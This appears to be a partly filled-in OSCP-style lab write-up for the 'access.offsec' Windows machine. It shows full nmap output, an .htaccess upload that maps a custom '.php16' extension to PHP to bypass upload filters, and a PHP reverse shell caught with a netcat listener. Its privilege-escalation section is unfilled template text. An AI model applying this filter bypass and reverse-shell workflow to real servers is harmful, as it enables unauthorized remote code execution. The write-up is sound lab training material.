# OSCP Write-up: <Machine / Lab Name>

## 1. Machine Information
* **Target IP:** `192.168.x.187`
* **OS:** Windows
* **Difficulty:** Intermediate
* **Attack Summary:** 
---

## 2. Reconnaissance & Enumeration

### 2.1. Port & Service Scan
```bash
nmap -sV -sC -A -T4 --open -p- 192.168.x.97 -oN nmap-192.168.x.97.txt
```
```text
cat nmap-192.168.x.187.txt 
# Nmap 7.991 scan initiated Wed Nov 18 13:38:05 2026 as: /usr/lib/nmap/nmap --privileged -sV -sC -A -T4 --open -p- -oN nmap-192.168.x.187.txt 192.168.130.187
Nmap scan report for 192.168.130.187
Host is up (0.051s latency).
Not shown: 65443 closed tcp ports (reset), 65 filtered tcp ports (no-response)
Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Apache httpd 2.4.48 ((Win64) OpenSSL/1.1.1k PHP/8.0.7)
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-title: Access The Event
|_http-server-header: Apache/2.4.48 (Win64) OpenSSL/1.1.1k PHP/8.0.7
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-11-18 18:38:32Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: access.offsec, Site: Default-First-Site-Name)
443/tcp   open  ssl/http      Apache httpd 2.4.48 ((Win64) OpenSSL/1.1.1k PHP/8.0.7)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=localhost
| Not valid before: 2009-11-10T23:48:47
|_Not valid after:  2019-11-08T23:48:47
| tls-alpn: 
|_  http/1.1
|_http-title: Access The Event
|_http-server-header: Apache/2.4.48 (Win64) OpenSSL/1.1.1k PHP/8.0.7
| http-methods: 
|_  Potentially risky methods: TRACE
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: access.offsec, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49664/tcp open  msrpc         Microsoft Windows RPC
49665/tcp open  msrpc         Microsoft Windows RPC
49666/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
49669/tcp open  msrpc         Microsoft Windows RPC
49670/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49671/tcp open  msrpc         Microsoft Windows RPC
49674/tcp open  msrpc         Microsoft Windows RPC
49679/tcp open  msrpc         Microsoft Windows RPC
49701/tcp open  msrpc         Microsoft Windows RPC
49785/tcp open  msrpc         Microsoft Windows RPC
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.991%E=4%D=11/18%OT=53%CT=1%CU=31028%PV=Y%DS=4%DC=T%G=Y%TM=6AFDF
OS:0F3%P=x86_64-pc-linux-gnu)SEQ(SP=105%GCD=1%ISR=109%TI=I%CI=I%TS=U)SEQ(SP
OS:=106%GCD=1%ISR=10B%TI=I%CI=I%TS=U)SEQ(SP=106%GCD=1%ISR=10D%TI=I%CI=I%TS=
OS:U)SEQ(SP=107%GCD=1%ISR=109%TI=I%CI=I%TS=U)SEQ(SP=FF%GCD=1%ISR=10E%TI=I%C
OS:I=I%TS=U)OPS(O1=M578NW8NNS%O2=M578NW8NNS%O3=M578NW8%O4=M578NW8NNS%O5=M57
OS:8NW8NNS%O6=M578NNS)WIN(W1=FFFF%W2=FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FF70)E
OS:CN(R=Y%DF=Y%T=80%W=FFFF%O=M578NW8NNS%CC=Y%Q=)T1(R=Y%DF=Y%T=80%S=O%A=S+%F
OS:=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=80%W=0%S=A%A=O%F=R%O=%RD=0%Q=)T5
OS:(R=Y%DF=Y%T=80%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=Y%DF=Y%T=80%W=0%S=A%A=O
OS:%F=R%O=%RD=0%Q=)T7(R=N)U1(R=Y%DF=N%T=80%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=
OS:G%RUCK=G%RUD=G)IE(R=N)

Network Distance: 4 hops
Service Info: Host: SERVER; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2026-11-18T18:39:38
|_  start_date: N/A

TRACEROUTE (using port 139/tcp)
HOP RTT      ADDRESS
1   51.80 ms 192.168.45.1
2   51.72 ms 192.168.45.254
3   51.86 ms 192.168.251.1
4   51.96 ms 192.168.130.187

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Wed Nov 18 13:39:47 2026 -- 1 IP address (1 host up) scanned in 102.28 seconds
```
### 2.2. Host Resolution 
Added the target hostname to `/etc/hosts` for name resolution and virtual host:

```bash
echo "192.168.x.187 access.offsec" | sudo tee -a /etc/hosts
cat /etc/hosts
```

## 3. Initial Access (Foothold)

### 3.1. Vulnerability Analysis
The application allows uploading `.htaccess` files without proper restriction, enabling us to map a custom extension (`.php16`) to the PHP handler (`AddType application/x-httpd-php .php16`) and bypass extension filters to achieve remote code execution via an uploaded `.php16` payload.


### 3.2. Exploitation
#### 3.2.1 Creating `.htaccess` and Payload
First, create an `.htaccess` file to instruct Apache to execute `.php16`
```bash
echo 'AddType application/x-httpd-php .php16' > .htaccess
```
Second, prepare the payload file (e.g., `reverseshellivansincek.php16`):
```text
open www.revshells.com -> change Ip and Port -> PHP Ivan Sincek -> reverseshellivansincek.php16
```
#### 3.2.2 Exploit
First, Uploading `.htaccess` and `reverseshellivansincek.php16`

![Upload .htaccess](./assets/htaccess-upload.png)
![Upload .reverseshellivansincek.php16](./assets/reverseshellivansincek.php16-upload.png)

Start a `rlwrap`-wrapped Netcat listener to catch the incoming reverse shell:

```bash
rlwrap nc -lvnp <Port>
```
Access `http://access.offsec/Uploads/reverseshellivansincek.php16` to execute the uploaded payload and trigger an incoming reverse shell to the listener.
Switch back to the listener terminal to verify the incoming reverse shell:
![Reverse shell](./assets/reverse-shell.png)



---

## 4. Privilege Escalation

### 4.1. Local Enumeration
Enumerate local host state to identify escalation vectors:

```bash
# Linux
id
sudo -l
find / -perm -4000 -type f 2>/dev/null

# Windows
whoami /priv
systeminfo
```
![Local enumeration](./assets/04-local-enum.png)

### 4.2. Escalation Path
Detail how the weakness was leveraged (e.g., SUID binary, sudo misconfiguration, cron job, stored credentials, unquoted service path, token impersonation) to gain administrative control:

```bash
# Privilege escalation commands or steps
```
![Privilege escalation](./assets/05-privesc.png)

**Result:** Elevated privileges to `root` / `NT AUTHORITY\SYSTEM`.

---

## 5. Post-Exploitation & Remediation

### 5.1. Key Takeaways
* Highlight the main security lessons learned from the target.

### 5.2. Remediation
* **Root Fix:** Patch vulnerable software, sanitize/validate user input, fix permissions, or rotate exposed secrets.
* **Defense-in-Depth:** Restrict network exposure, enforce least privilege, and enable relevant logging/monitoring.